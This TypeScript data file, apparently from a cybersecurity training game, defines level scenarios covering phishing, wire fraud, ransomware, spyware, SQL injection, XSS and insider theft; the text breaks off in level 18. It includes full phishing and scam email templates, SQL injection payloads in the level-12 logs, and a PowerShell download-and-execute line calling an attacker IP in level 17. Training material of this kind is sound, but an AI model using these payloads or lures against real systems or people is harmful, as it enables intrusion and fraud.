// Level-specific rich content for every tool/scenario
// Each level gets unique emails, files, logs, IPs, threats, etc.

export interface EmailContent {
  from: string;
  fromDisplay: string;
  to: string;
  subject: string;
  date: string;
  body: string;
  spoofed: boolean;
  phishingUrl?: string;
}

export interface FileEntry {
  name: string;
  type: string;
  size: string;
  modified: string;
  path: string;
  suspicious: boolean;
  threat?: string;
  notes?: string;
}

export interface LogEntry {
  time: string;
  type: string;
  level: 'CRITICAL' | 'WARNING' | 'SUCCESS' | 'INFO';
  message: string;
  suspicious: boolean;
}

export interface NetworkConnection {
  src: string;
  dst: string;
  port: number;
  proto: string;
  bytes: string;
  status: string;
  suspicious: boolean;
  label: string;
}

export interface ThreatEntry {
  name: string;
  threat: string;
  path: string;
  risk: 'CRITICAL' | 'HIGH' | 'MEDIUM';
}

export interface IPEntry {
  ip: string;
  country: string;
  type: string;
  risk: 'CRITICAL' | 'HIGH' | 'MEDIUM';
  attempts?: number;
}

export interface LevelContent {
  email?: EmailContent;
  files?: FileEntry[];
  logs?: LogEntry[];
  connections?: NetworkConnection[];
  threats?: ThreatEntry[];
  ips?: IPEntry[];
  browserUrl?: string;
  browserSite?: { title: string; ssl: boolean; suspicious: boolean; content: string };
  terminalContext?: string;
  scenarioAlert?: string;
}

export const levelContent: Record<number, LevelContent> = {
  1: {
    email: {
      from: 'it-support@c0mpany-secure.net',
      fromDisplay: 'IT Security Team',
      to: 'all-staff@company.com',
      subject: '⚠ URGENT: Mandatory Account Verification',
      date: 'Today, 9:14 AM',
      spoofed: true,
      phishingUrl: 'http://company-login.secure-verify.ru/auth?token=A7X9',
      body: `Dear Valued Employee,

Our security monitoring systems have flagged your account for unusual 
activity. To prevent unauthorized access, you MUST verify your 
credentials within the next 2 hours.

⚠ CLICK HERE TO VERIFY YOUR ACCOUNT:
http://company-login.secure-verify.ru/auth?token=A7X9

Warning: Failure to verify will result in immediate account suspension
and loss of access to all company systems.

This is an automated security alert. Please do not reply.

Best regards,
IT Security Support Team
Helpdesk: +1-800-ITSEC-01`,
    },
    threats: [
      { name: 'phishing_kit_v2.zip', threat: 'Phishing.Kit.Credential', path: 'C:\\Temp\\', risk: 'CRITICAL' },
    ],
    ips: [
      { ip: '185.220.101.47', country: 'RU', type: 'Phishing Server', risk: 'CRITICAL', attempts: 1 },
    ],
    scenarioAlert: 'Mass phishing email detected — multiple employees received suspicious emails from spoofed IT support address.',
  },

  2: {
    email: {
      from: 'james.morrison.bd@boarrd-member.com',
      fromDisplay: 'James Morrison (Board)',
      to: 'sarah.chen@company.com',
      subject: 'RE: Meridian Acquisition — Urgent Wire Transfer Needed',
      date: 'Today, 11:47 AM',
      spoofed: true,
      body: `Hi Sarah,

Following up on our discussion at last Tuesday's board meeting regarding 
the Meridian acquisition. As we agreed, legal has finalized all terms 
and we need to move the initial deposit today to secure our position.

Please wire $340,000 to:
  Bank: First International Bank (Cayman Islands)
  Account: 7749-2831-0056-3341
  Routing: 082736451
  Reference: MERIDIAN-ACQ-Q4

This is extremely time-sensitive — the competing bid closes at 3PM EST.
Please confirm transfer completion via my mobile: +1 (347) 555-0193.

Do NOT use regular channels for this — it needs to stay confidential 
until the announcement. Legal explicitly asked us to avoid email trails.

Best,
James Morrison
Board Member & Strategic Advisor`,
    },
    ips: [
      { ip: '104.18.22.47', country: 'US', type: 'Email Spoofing Server', risk: 'HIGH', attempts: 1 },
      { ip: '45.33.20.156', country: 'KY', type: 'Money Mule Server', risk: 'CRITICAL', attempts: 1 },
    ],
    logs: [
      { time: '11:46:22', type: 'MAIL', level: 'WARNING', message: 'SPF check FAILED for james.morrison.bd@boarrd-member.com', suspicious: true },
      { time: '11:46:22', type: 'MAIL', level: 'WARNING', message: 'DKIM signature INVALID — domain mismatch detected', suspicious: true },
      { time: '11:46:23', type: 'MAIL', level: 'CRITICAL', message: 'Domain "boarrd-member.com" registered 4 days ago — typosquat risk', suspicious: true },
      { time: '11:47:01', type: 'MAIL', level: 'INFO', message: 'Email delivered to sarah.chen@company.com', suspicious: false },
    ],
    scenarioAlert: 'CEO email request for $340,000 wire transfer — BEC attack suspected.',
  },

  3: {
    browserUrl: 'https://cornpany-portal.login-secure.ru',
    browserSite: {
      title: 'Company Employee Portal — Login [FAKE]',
      ssl: false,
      suspicious: true,
      content: 'Credential harvesting page mimicking company login portal.',
    },
    ips: [
      { ip: '91.108.4.179', country: 'RU', type: 'Phishing Host', risk: 'CRITICAL', attempts: 47 },
      { ip: '173.212.200.103', country: 'DE', type: 'Redirect Server', risk: 'HIGH', attempts: 12 },
    ],
    logs: [
      { time: '08:12:44', type: 'DNS', level: 'WARNING', message: 'DNS lookup: cornpany-portal.login-secure.ru → 91.108.4.179', suspicious: true },
      { time: '08:13:01', type: 'HTTP', level: 'CRITICAL', message: 'POST /auth/login — credentials submitted to external server', suspicious: true },
      { time: '08:13:02', type: 'AUTH', level: 'CRITICAL', message: 'User credentials captured by external site (13 users affected)', suspicious: true },
      { time: '08:45:11', type: 'AUTH', level: 'WARNING', message: 'Unusual login attempts using harvested credentials', suspicious: true },
    ],
    scenarioAlert: 'Credential harvesting site discovered — 13 users may have entered passwords on fake login page.',
  },

  4: {
    logs: [
      { time: '14:22:01', type: 'AUTH', level: 'WARNING', message: 'Failed login: user "admin" — invalid password (attempt 1/∞)', suspicious: true },
      { time: '14:22:03', type: 'AUTH', level: 'WARNING', message: 'Failed login: user "admin" — invalid password (attempt 2/∞)', suspicious: true },
      { time: '14:22:05', type: 'AUTH', level: 'WARNING', message: 'Failed login: user "admin" — invalid password (attempt 3/∞)', suspicious: true },
      { time: '14:22:18', type: 'AUTH', level: 'CRITICAL', message: 'Successful login: user "john.doe" — password "Summer2024!" matched dictionary', suspicious: true },
      { time: '14:22:19', type: 'AUTH', level: 'CRITICAL', message: 'Successful login: user "lisa.park" — password "company123" matched dictionary', suspicious: true },
      { time: '14:23:44', type: 'AUTH', level: 'CRITICAL', message: 'Successful login: user "mike.smith" — password "Password1" matched dictionary', suspicious: true },
      { time: '14:30:00', type: 'AUTH', level: 'INFO', message: 'Normal login: user "security.team" from 10.0.0.5', suspicious: false },
    ],
    ips: [
      { ip: '192.168.1.105', country: 'LOCAL', type: 'Dictionary Attack Source', risk: 'CRITICAL', attempts: 4820 },
      { ip: '10.0.0.89', country: 'LOCAL', type: 'Compromised Internal Host', risk: 'HIGH', attempts: 32 },
    ],
    threats: [
      { name: 'wordlist_rockyou.txt', threat: 'Attack.Dictionary.Wordlist', path: 'C:\\Tools\\', risk: 'HIGH' },
      { name: 'hydra.exe', threat: 'HackTool.Hydra.PasswordCracker', path: 'C:\\Tools\\', risk: 'CRITICAL' },
    ],
    scenarioAlert: 'Dictionary attack in progress — 3 accounts compromised with weak passwords in under 2 minutes.',
  },

  5: {
    connections: [
      { src: '185.220.0.1', dst: '10.0.0.1', port: 443, proto: 'TCP', bytes: '12.4GB', status: 'FLOOD', suspicious: true, label: '⚠ DDoS Botnet Node' },
      { src: '185.220.0.2', dst: '10.0.0.1', port: 443, proto: 'TCP', bytes: '11.2GB', status: 'FLOOD', suspicious: true, label: '⚠ DDoS Botnet Node' },
      { src: '185.220.0.3', dst: '10.0.0.1', port: 443, proto: 'TCP', bytes: '9.8GB', status: 'FLOOD', suspicious: true, label: '⚠ DDoS Botnet Node' },
      { src: '45.33.32.156', dst: '10.0.0.1', port: 22, proto: 'TCP', bytes: '234KB', status: 'BRUTE', suspicious: true, label: '⚠ SSH Brute Force' },
      { src: '10.0.0.5', dst: '8.8.8.8', port: 53, proto: 'UDP', bytes: '2KB', status: 'NORMAL', suspicious: false, label: 'DNS Query' },
    ],
    ips: [
      { ip: '185.220.0.1', country: 'RU', type: 'Botnet C2 — Brute Force', risk: 'CRITICAL', attempts: 58291 },
      { ip: '185.220.0.2', country: 'CN', type: 'Botnet Node — Brute Force', risk: 'CRITICAL', attempts: 44182 },
      { ip: '185.220.0.3', country: 'IR', type: 'Botnet Node — Brute Force', risk: 'HIGH', attempts: 39020 },
      { ip: '45.33.32.156', country: 'US', type: 'SSH Brute Force Source', risk: 'HIGH', attempts: 12445 },
    ],
    scenarioAlert: 'Distributed brute force attack from 1,200+ IPs — admin panel response time at 8.2 seconds. System degrading.',
  },

  6: {
    threats: [
      { name: 'FlashPlayerUpdate.exe', threat: 'Trojan.Dropper.Generic', path: 'C:\\Users\\jsmith\\Downloads\\', risk: 'CRITICAL' },
      { name: 'winsvchost32.dll', threat: 'Backdoor.NetBot.x64', path: 'C:\\Windows\\System32\\', risk: 'CRITICAL' },
      { name: 'schedtask_updater.xml', threat: 'Persistence.ScheduledTask', path: 'C:\\Windows\\Tasks\\', risk: 'HIGH' },
      { name: 'def_override.bat', threat: 'Malware.DefenderDisabler', path: 'C:\\ProgramData\\', risk: 'HIGH' },
    ],
    files: [
      { name: 'FlashPlayerUpdate.exe', type: 'exe', size: '4.2MB', modified: '3h ago', path: 'C:\\Users\\jsmith\\Downloads\\', suspicious: true, threat: 'Trojan.Dropper.Generic', notes: 'Fake Flash installer downloaded from malicious site' },
      { name: 'winsvchost32.dll', type: 'dll', size: '892KB', modified: '3h ago', path: 'C:\\Windows\\System32\\', suspicious: true, threat: 'Backdoor.NetBot.x64', notes: 'Disguised as system file, communicates with C2 server' },
      { name: 'def_override.bat', type: 'bat', size: '3KB', modified: '3h ago', path: 'C:\\ProgramData\\', suspicious: true, threat: 'Malware.DefenderDisabler', notes: 'Disables Windows Defender and security features' },
      { name: 'Q4_Report.xlsx', type: 'xlsx', size: '145KB', modified: '2d ago', path: 'C:\\Users\\jsmith\\Documents\\', suspicious: false },
      { name: 'meeting_notes.docx', type: 'docx', size: '89KB', modified: '5d ago', path: 'C:\\Users\\jsmith\\Documents\\', suspicious: false },
    ],
    logs: [
      { time: '11:22:14', type: 'FILE', level: 'WARNING', message: 'FlashPlayerUpdate.exe downloaded from hxxp://flash-update-dl.ru', suspicious: true },
      { time: '11:22:31', type: 'PROC', level: 'CRITICAL', message: 'FlashPlayerUpdate.exe executed — spawned 4 child processes', suspicious: true },
      { time: '11:22:33', type: 'SYS', level: 'CRITICAL', message: 'Windows Defender real-time protection DISABLED by def_override.bat', suspicious: true },
      { time: '11:22:40', type: 'NET', level: 'WARNING', message: 'winsvchost32.dll establishing outbound connection to 185.220.101.47:4444', suspicious: true },
    ],
    scenarioAlert: 'Malware infection confirmed — Windows Defender disabled, backdoor installed and connecting to C2 server.',
  },

  7: {
    files: [
      { name: 'ProCalc_Pro_Free.exe', type: 'exe', size: '18.4MB', modified: '6h ago', path: 'C:\\Users\\mlee\\Downloads\\', suspicious: true, threat: 'Trojan.RAT.Warzone', notes: 'Legitimate-looking productivity app bundled with RAT' },
      { name: 'procalc_helper.dll', type: 'dll', size: '2.1MB', modified: '6h ago', path: 'C:\\ProgramData\\ProCalc\\', suspicious: true, threat: 'Backdoor.RAT.Component', notes: 'RAT component disguised as app helper DLL' },
      { name: 'ProCalc.exe', type: 'exe', size: '12MB', modified: '6h ago', path: 'C:\\Program Files\\ProCalc\\', suspicious: false, notes: 'Legitimate application front-end' },
    ],
    connections: [
      { src: '10.0.0.18', dst: '185.220.101.47', port: 4444, proto: 'TCP', bytes: '45MB', status: 'ESTABLISHED', suspicious: true, label: '⚠ RAT C2 Beacon' },
      { src: '10.0.0.18', dst: '91.108.8.33', port: 443, proto: 'TCP', bytes: '12MB', status: 'ESTABLISHED', suspicious: true, label: '⚠ Data Exfiltration' },
      { src: '10.0.0.18', dst: '216.58.211.1', port: 443, proto: 'TCP', bytes: '780KB', status: 'ESTABLISHED', suspicious: false, label: 'Google (normal)' },
    ],
    threats: [
      { name: 'ProCalc_Pro_Free.exe', threat: 'Trojan.RAT.Warzone', path: 'C:\\Users\\mlee\\Downloads\\', risk: 'CRITICAL' },
      { name: 'procalc_helper.dll', threat: 'Backdoor.RAT.Component', path: 'C:\\ProgramData\\ProCalc\\', risk: 'CRITICAL' },
    ],
    logs: [
      { time: '14:01:12', type: 'PROC', level: 'INFO', message: 'ProCalc_Pro_Free.exe installed by user mlee', suspicious: false },
      { time: '14:01:44', type: 'NET', level: 'WARNING', message: 'procalc_helper.dll: outbound connection to 185.220.101.47:4444', suspicious: true },
      { time: '14:02:11', type: 'FILE', level: 'CRITICAL', message: 'procalc_helper.dll: accessing Documents, Desktop, browser credentials', suspicious: true },
      { time: '14:02:30', type: 'NET', level: 'CRITICAL', message: 'Data exfiltration detected: 12MB sent to 91.108.8.33', suspicious: true },
    ],
    scenarioAlert: 'Trojan discovered — free productivity app contains remote access tool actively exfiltrating user data.',
  },

  8: {
    files: [
      { name: 'RESTORE_YOUR_FILES.txt', type: 'txt', size: '2KB', modified: 'just now', path: 'C:\\', suspicious: true, threat: 'Ransomware.LockBit.Ransom', notes: 'RANSOM NOTE — demands $50,000 in Bitcoin within 72h' },
      { name: 'RESTORE_YOUR_FILES.txt', type: 'txt', size: '2KB', modified: 'just now', path: 'C:\\Users\\', suspicious: true, threat: 'Ransomware.LockBit.Ransom', notes: 'RANSOM NOTE copy' },
      { name: 'Q4_Financials.xlsx.LOCKED', type: 'LOCKED', size: '1.4MB', modified: 'just now', path: 'C:\\Finance\\', suspicious: true, threat: 'Encrypted file', notes: 'Encrypted by ransomware — cannot open' },
      { name: 'customer_database.sql.LOCKED', type: 'LOCKED', size: '234MB', modified: 'just now', path: 'C:\\Data\\', suspicious: true, threat: 'Encrypted file', notes: 'Encrypted by ransomware — cannot open' },
      { name: 'backup_2024.tar.LOCKED', type: 'LOCKED', size: '4.2GB', modified: 'just now', path: 'C:\\Backups\\', suspicious: true, threat: 'Encrypted file', notes: 'Network backups also encrypted!' },
    ],
    connections: [
      { src: '10.0.0.0/24', dst: '185.149.120.3', port: 443, proto: 'TCP', bytes: '8.2GB', status: 'EXFIL', suspicious: true, label: '⚠ LockBit Exfiltration Server' },
      { src: '10.0.0.15', dst: '10.0.0.0/24', port: 445, proto: 'SMB', bytes: '4.5GB', status: 'SPREADING', suspicious: true, label: '⚠ Ransomware Lateral Spread' },
    ],
    threats: [
      { name: 'svhost.exe', threat: 'Ransomware.LockBit.3.0', path: 'C:\\Windows\\Temp\\', risk: 'CRITICAL' },
      { name: 'shadowkill.bat', threat: 'Ransomware.ShadowCopyDeleter', path: 'C:\\Windows\\Temp\\', risk: 'CRITICAL' },
    ],
    logs: [
      { time: '02:14:33', type: 'PROC', level: 'CRITICAL', message: 'svhost.exe started encryption of C:\\ — LockBit 3.0 detected!', suspicious: true },
      { time: '02:14:41', type: 'SYS', level: 'CRITICAL', message: 'All VSS (Volume Shadow Copies) deleted — backup recovery blocked', suspicious: true },
      { time: '02:14:55', type: 'NET', level: 'CRITICAL', message: 'Lateral spread via SMB — 47 hosts now infected', suspicious: true },
      { time: '02:15:02', type: 'NET', level: 'CRITICAL', message: 'Data exfiltration to 185.149.120.3 — 8.2GB sent (double extortion)', suspicious: true },
    ],
    scenarioAlert: '🚨 RANSOMWARE ACTIVE — LockBit 3.0 is encrypting files across the network. 47 hosts affected. Act immediately!',
  },

  9: {
    threats: [
      { name: 'keylogger_svc.dll', threat: 'Spyware.Keylogger.Silent', path: 'C:\\Windows\\System32\\', risk: 'CRITICAL' },
      { name: 'camspy_agent.exe', threat: 'Spyware.RAT.Webcam', path: 'C:\\AppData\\Local\\', risk: 'CRITICAL' },
      { name: 'browser_stealer.dll', threat: 'Spyware.BrowserStealer', path: 'C:\\AppData\\Roaming\\', risk: 'HIGH' },
    ],
    connections: [
      { src: '10.0.0.22', dst: '78.46.207.99', port: 443, proto: 'TCP', bytes: '890MB', status: 'ESTABLISHED', suspicious: true, label: '⚠ Keylog Upload Server' },
      { src: '10.0.0.22', dst: '91.108.4.100', port: 8443, proto: 'TCP', bytes: '2.4GB', status: 'ESTABLISHED', suspicious: true, label: '⚠ Webcam Stream' },
      { src: '10.0.0.22', dst: '8.8.8.8', port: 53, proto: 'UDP', bytes: '4KB', status: 'NORMAL', suspicious: false, label: 'DNS' },
    ],
    logs: [
      { time: '08:00:01', type: 'SYS', level: 'INFO', message: 'User session started — keylogger_svc.dll activated', suspicious: true },
      { time: '08:00:02', type: 'PRIV', level: 'WARNING', message: 'camspy_agent.exe accessed webcam device (no user prompt)', suspicious: true },
      { time: '08:02:44', type: 'NET', level: 'CRITICAL', message: 'keylogger_svc.dll transmitted 891MB of keystroke data to 78.46.207.99', suspicious: true },
      { time: '08:15:30', type: 'PRIV', level: 'CRITICAL', message: 'browser_stealer.dll extracted saved passwords from Chrome (87 credentials)', suspicious: true },
    ],
    scenarioAlert: 'Spyware detected — employee webcam, keystrokes and browser credentials being actively monitored and transmitted.',
  },

  10: {
    connections: [
      { src: '192.168.100.88', dst: '10.0.0.0/24', port: 0, proto: 'TCP', bytes: '14MB', status: 'SCANNING', suspicious: true, label: '⚠ Unknown Device — Port Scan' },
      { src: '192.168.100.88', dst: '10.0.0.10', port: 3389, proto: 'TCP', bytes: '1.2GB', status: 'ESTABLISHED', suspicious: true, label: '⚠ RDP Lateral Movement' },
      { src: '10.0.0.10', dst: '10.0.0.50', port: 445, proto: 'SMB', bytes: '450MB', status: 'ESTABLISHED', suspicious: true, label: '⚠ SMB Pivot' },
      { src: '10.0.0.10', dst: '10.0.0.1', port: 3389, proto: 'TCP', bytes: '220MB', status: 'ESTABLISHED', suspicious: true, label: '⚠ DC Access Attempt' },
      { src: '10.0.0.5', dst: '8.8.8.8', port: 53, proto: 'UDP', bytes: '2KB', status: 'NORMAL', suspicious: false, label: 'DNS (normal)' },
    ],
    ips: [
      { ip: '192.168.100.88', country: 'LOCAL', type: 'Unknown Rogue Device', risk: 'CRITICAL', attempts: 2044 },
      { ip: '10.0.0.10', country: 'LOCAL', type: 'Compromised Workstation', risk: 'HIGH', attempts: 12 },
    ],
    logs: [
      { time: '03:44:12', type: 'NET', level: 'WARNING', message: 'New device 192.168.100.88 joined network — not in asset registry', suspicious: true },
      { time: '03:44:25', type: 'NET', level: 'CRITICAL', message: '192.168.100.88 performed nmap scan of entire /24 subnet', suspicious: true },
      { time: '03:45:11', type: 'AUTH', level: 'CRITICAL', message: 'RDP auth from 192.168.100.88 to 10.0.0.10 — pass-the-hash attack', suspicious: true },
      { time: '03:45:44', type: 'AUTH', level: 'CRITICAL', message: 'Lateral movement: 10.0.0.10 → 10.0.0.50 via SMB share access', suspicious: true },
      { time: '03:46:01', type: 'AUTH', level: 'CRITICAL', message: 'Domain Controller 10.0.0.1 being accessed — critical escalation!', suspicious: true },
    ],
    scenarioAlert: 'Network intrusion confirmed — unknown device performing reconnaissance and moving laterally toward Domain Controller.',
  },

  11: {
    ips: [
      { ip: '197.231.221.211', country: 'NG', type: 'APT29 Known IOC', risk: 'CRITICAL', attempts: 843 },
      { ip: '185.220.101.34', country: 'RU', type: 'Cobalt Strike C2', risk: 'CRITICAL', attempts: 201 },
      { ip: '45.142.212.100', country: 'NL', type: 'Port Scanner — Mirai', risk: 'HIGH', attempts: 5490 },
      { ip: '193.32.162.175', country: 'UA', type: 'Exploit Scanner', risk: 'HIGH', attempts: 1284 },
      { ip: '23.129.64.214', country: 'US', type: 'Tor Exit Node', risk: 'MEDIUM', attempts: 92 },
    ],
    connections: [
      { src: '197.231.221.211', dst: '10.0.0.1', port: 443, proto: 'TCP', bytes: '4.2MB', status: 'PROBING', suspicious: true, label: '⚠ APT29 Reconnaissance' },
      { src: '45.142.212.100', dst: '10.0.0.0/24', port: 0, proto: 'TCP', bytes: '780KB', status: 'SCANNING', suspicious: true, label: '⚠ Mirai Botnet Scan' },
    ],
    logs: [
      { time: '09:11:02', type: 'IDS', level: 'CRITICAL', message: 'Threat Intel Match: 197.231.221.211 linked to APT29 (Cozy Bear)', suspicious: true },
      { time: '09:11:14', type: 'IDS', level: 'CRITICAL', message: 'Threat Intel Match: 185.220.101.34 — active Cobalt Strike C2 server', suspicious: true },
      { time: '09:12:44', type: 'NET', level: 'WARNING', message: '45.142.212.100 scanning ports 22,80,443,3389 across subnet', suspicious: true },
      { time: '09:15:33', type: 'NET', level: 'INFO', message: 'Normal outbound traffic from 10.0.0.5 to known safe IPs', suspicious: false },
    ],
    scenarioAlert: 'Multiple APT-linked IPs probing the network. Intelligence feeds indicate coordinated reconnaissance campaign.',
  },

  12: {
    logs: [
      { time: '10:24:11', type: 'WAF', level: 'WARNING', message: "SQLi attempt: GET /search?q=' OR '1'='1 — blocked by WAF", suspicious: true },
      { time: '10:24:15', type: 'WAF', level: 'WARNING', message: "SQLi attempt: GET /search?q=1; DROP TABLE users-- — blocked", suspicious: true },
      { time: '10:24:33', type: 'WAF', level: 'CRITICAL', message: "SQLi bypass: GET /search?q=1/*!UNION*/SELECT null,username,password FROM users-- SUCCESS!", suspicious: true },
      { time: '10:24:34', type: 'DB', level: 'CRITICAL', message: 'Database query returned 4,891 user records to attacker', suspicious: true },
      { time: '10:24:35', type: 'DB', level: 'CRITICAL', message: 'Attacker executing: SELECT * FROM admin_accounts WHERE 1=1', suspicious: true },
    ],
    browserUrl: 'https://company-app.internal/search?q=1',
    browserSite: {
      title: 'Company App — Search Page [VULNERABLE]',
      ssl: true,
      suspicious: true,
      content: 'Search form vulnerable to SQL injection. Check the URL parameters and response data.',
    },
    ips: [
      { ip: '91.108.4.222', country: 'DE', type: 'SQLi Attack Source', risk: 'CRITICAL', attempts: 145 },
    ],
    scenarioAlert: 'SQL injection attack bypassed WAF — 4,891 user records including hashed passwords exfiltrated from database.',
  },

  13: {
    browserUrl: 'https://company-forum.internal/thread/1337',
    browserSite: {
      title: 'Company Forum — General Discussion',
      ssl: true,
      suspicious: true,
      content: 'Forum post contains injected JavaScript. Users visiting this thread are having their session cookies stolen.',
    },
    logs: [
      { time: '14:33:22', type: 'WAF', level: 'WARNING', message: 'XSS attempt in forum post by user "new_member_99" — not blocked', suspicious: true },
      { time: '14:33:23', type: 'HTTP', level: 'CRITICAL', message: 'Stored XSS persisted to database — will execute for all viewers', suspicious: true },
      { time: '14:45:11', type: 'AUTH', level: 'CRITICAL', message: 'Session cookie hijack: admin account session stolen via XSS', suspicious: true },
      { time: '14:45:18', type: 'AUTH', level: 'CRITICAL', message: 'Unauthorized admin access using hijacked session token', suspicious: true },
      { time: '15:02:44', type: 'AUTH', level: 'CRITICAL', message: '47 user sessions compromised — cookies sent to 78.46.207.99', suspicious: true },
    ],
    ips: [
      { ip: '78.46.207.99', country: 'DE', type: 'XSS Cookie Collector', risk: 'CRITICAL', attempts: 1 },
    ],
    scenarioAlert: 'Stored XSS attack active — 47 user sessions hijacked, admin account compromised via stolen session cookie.',
  },

  14: {
    files: [
      { name: 'customer_pii_export.sql', type: 'sql', size: '12.4GB', modified: '3 weeks ago', path: 'C:\\Logs\\Unauthorized\\', suspicious: true, threat: 'Data Exfiltration Evidence', notes: 'Full customer PII database exported by compromised service account' },
      { name: 'financial_records_Q1-Q4.zip', type: 'zip', size: '4.2GB', modified: '3 weeks ago', path: 'C:\\Logs\\Unauthorized\\', suspicious: true, threat: 'Sensitive Financial Data', notes: 'Quarterly financials exfiltrated' },
      { name: 'employee_ssn_records.xlsx', type: 'xlsx', size: '890MB', modified: '3 weeks ago', path: 'C:\\Logs\\Unauthorized\\', suspicious: true, threat: 'Employee PII', notes: 'Employee SSNs and personal data stolen' },
    ],
    logs: [
      { time: '23 DAYS AGO', type: 'AUTH', level: 'WARNING', message: 'svc_reporting account logged in at 03:14 AM (unusual time)', suspicious: true },
      { time: '23 DAYS AGO', type: 'DB', level: 'CRITICAL', message: 'Full table dump: SELECT * FROM customers — 891,244 records', suspicious: true },
      { time: '22 DAYS AGO', type: 'DB', level: 'CRITICAL', message: 'Full table dump: SELECT * FROM financial_transactions', suspicious: true },
      { time: '15 DAYS AGO', type: 'NET', level: 'CRITICAL', message: '12.4GB transferred to external FTP server 45.33.32.156', suspicious: true },
      { time: '1 DAY AGO', type: 'INTEL', level: 'CRITICAL', message: 'Dark web alert: company customer data appears on breach forum', suspicious: true },
    ],
    ips: [
      { ip: '45.33.32.156', country: 'RU', type: 'Exfiltration FTP Server', risk: 'CRITICAL', attempts: 1 },
      { ip: '10.0.0.92', country: 'LOCAL', type: 'Compromised Service Account Host', risk: 'HIGH', attempts: 2 },
    ],
    scenarioAlert: '🚨 MAJOR DATA BREACH — 891,244 customer records and financial data exfiltrated over 23 days. Dark web exposure confirmed.',
  },

  15: {
    logs: [
      { time: '2 DAYS AGO', type: 'AUTH', level: 'INFO', message: 'Employee david.watts terminated — standard offboarding completed', suspicious: false },
      { time: 'YESTERDAY', type: 'AUTH', level: 'CRITICAL', message: 'david.watts logged into Salesforce CRM — account not disabled in SaaS', suspicious: true },
      { time: 'YESTERDAY', type: 'FILE', level: 'CRITICAL', message: 'david.watts exported full customer contact list (12,400 records) to personal Gmail', suspicious: true },
      { time: 'YESTERDAY', type: 'MAIL', level: 'CRITICAL', message: 'david.watts set up email forward rule: all mail → d.watts.personal@gmail.com', suspicious: true },
      { time: 'TODAY', type: 'AUTH', level: 'CRITICAL', message: 'david.watts accessed GitHub repo — downloaded proprietary source code', suspicious: true },
    ],
    files: [
      { name: 'customer_contacts_export.csv', type: 'csv', size: '8.4MB', modified: 'yesterday', path: 'OneDrive\\david.watts\\', suspicious: true, threat: 'Insider Exfiltration', notes: '12,400 customer contacts exported to personal account' },
      { name: 'proprietary_source_code.zip', type: 'zip', size: '234MB', modified: 'today', path: 'GitHub Download\\', suspicious: true, threat: 'IP Theft', notes: 'Full source code repository downloaded' },
    ],
    ips: [
      { ip: '172.217.4.37', country: 'US', type: 'Gmail SMTP (Exfiltration)', risk: 'HIGH', attempts: 1 },
    ],
    scenarioAlert: 'Insider threat active — terminated employee still has active SaaS access and is exfiltrating customer data and IP.',
  },

  16: {
    email: {
      from: 'it-vendor-support@microsofft-helpdesk.com',
      fromDisplay: 'Microsoft Support Team',
      to: 'reception@company.com',
      subject: 'RE: Your Support Ticket #MC-2024-88721 — Remote Session Required',
      date: 'Today, 2:33 PM',
      spoofed: true,
      body: `Hello,

Thank you for contacting Microsoft Support regarding your Office 365 
billing issue. We have reviewed your account and found an unauthorized 
charge of $2,340 that requires immediate investigation.

To resolve this issue and process your refund, we need to remotely 
access your system to verify billing permissions.

PLEASE FOLLOW THESE STEPS NOW:
1. Download our secure support tool: http://amydesk.remote-fix.ru/tool
2. Share the 6-digit code with our technician
3. Stay on the line — session takes 5-10 minutes

Your refund of $2,340 cannot be processed without remote verification.

⚠ This offer expires in 30 minutes. Please act NOW.

Microsoft Support Team
Case ID: MC-2024-88721
Technician: "Kevin" (Support ID: KV-4412)`,
    },
    logs: [
      { time: '14:30:11', type: 'MAIL', level: 'CRITICAL', message: 'Email from microsofft-helpdesk.com — typosquat of microsoft.com', suspicious: true },
      { time: '14:30:11', type: 'MAIL', level: 'WARNING', message: 'SPF check FAILED — not from Microsoft infrastructure', suspicious: true },
      { time: '14:33:44', type: 'CALL', level: 'WARNING', message: 'Inbound call from spoofed +1-800-642-7676 (pretending to be Microsoft)', suspicious: true },
      { time: '14:34:02', type: 'NET', level: 'CRITICAL', message: 'amydesk.remote-fix.ru download attempted from reception workstation', suspicious: true },
    ],
    scenarioAlert: 'Tech support scam in progress — attacker posing as Microsoft attempting to gain remote access via fear and urgency.',
  },

  17: {
    threats: [
      { name: 'USB_Drive_PAYROLL_Q4 (RubberDucky payload)', threat: 'HID.Attack.RubberDucky', path: 'USB:\\', risk: 'CRITICAL' },
      { name: 'autorun_backdoor.ps1', threat: 'Backdoor.PowerShell.Dropper', path: 'USB:\\SYSTEM\\', risk: 'CRITICAL' },
      { name: 'meterpreter.exe', threat: 'Backdoor.Metasploit.Meterpreter', path: 'C:\\Windows\\Temp\\', risk: 'CRITICAL' },
    ],
    files: [
      { name: 'PAYROLL_DATA_Q4_2024.pdf', type: 'pdf', size: '0KB', modified: 'unknown', path: 'USB:\\', suspicious: true, threat: 'Decoy File', notes: 'Decoy file — USB auto-executes PowerShell payload on insertion' },
      { name: 'autorun_backdoor.ps1', type: 'ps1', size: '14KB', modified: 'unknown', path: 'USB:\\SYSTEM\\', suspicious: true, threat: 'Backdoor.PowerShell', notes: 'Obfuscated PowerShell dropper — downloads and runs meterpreter' },
      { name: 'meterpreter.exe', type: 'exe', size: '445KB', modified: '12m ago', path: 'C:\\Windows\\Temp\\', suspicious: true, threat: 'Backdoor.Metasploit', notes: 'Meterpreter session opened to attacker 185.220.101.47:4444' },
    ],
    connections: [
      { src: '10.0.0.12', dst: '185.220.101.47', port: 4444, proto: 'TCP', bytes: '24MB', status: 'ESTABLISHED', suspicious: true, label: '⚠ Meterpreter C2 Session' },
      { src: '10.0.0.15', dst: '185.220.101.47', port: 4444, proto: 'TCP', bytes: '18MB', status: 'ESTABLISHED', suspicious: true, label: '⚠ Meterpreter C2 Session' },
    ],
    logs: [
      { time: '10:22:11', type: 'USB', level: 'WARNING', message: 'USB device inserted on workstation WS-012 (jdoe): VID/PID matches RubberDucky', suspicious: true },
      { time: '10:22:12', type: 'PROC', level: 'CRITICAL', message: 'PowerShell executed: IEX (New-Object Net.WebClient).DownloadString(\'http://185.220.101.47/payload\')', suspicious: true },
      { time: '10:22:14', type: 'NET', level: 'CRITICAL', message: 'Meterpreter session opened to 185.220.101.47:4444 (WS-012)', suspicious: true },
      { time: '10:23:01', type: 'USB', level: 'WARNING', message: 'Same USB device inserted on WS-015 (msmith)', suspicious: true },
    ],
    scenarioAlert: '🚨 USB RubberDucky attack — 3 workstations compromised via malicious USB drives left in breakroom and parking lot.',
  },

  18: {
    logs: [
      { time: '01:44:02', type: 'VPN', level: 'WARNING', message: 'Admin VPN login at unusual time: sysadmin account from 198.51.100.23', suspicious: true },
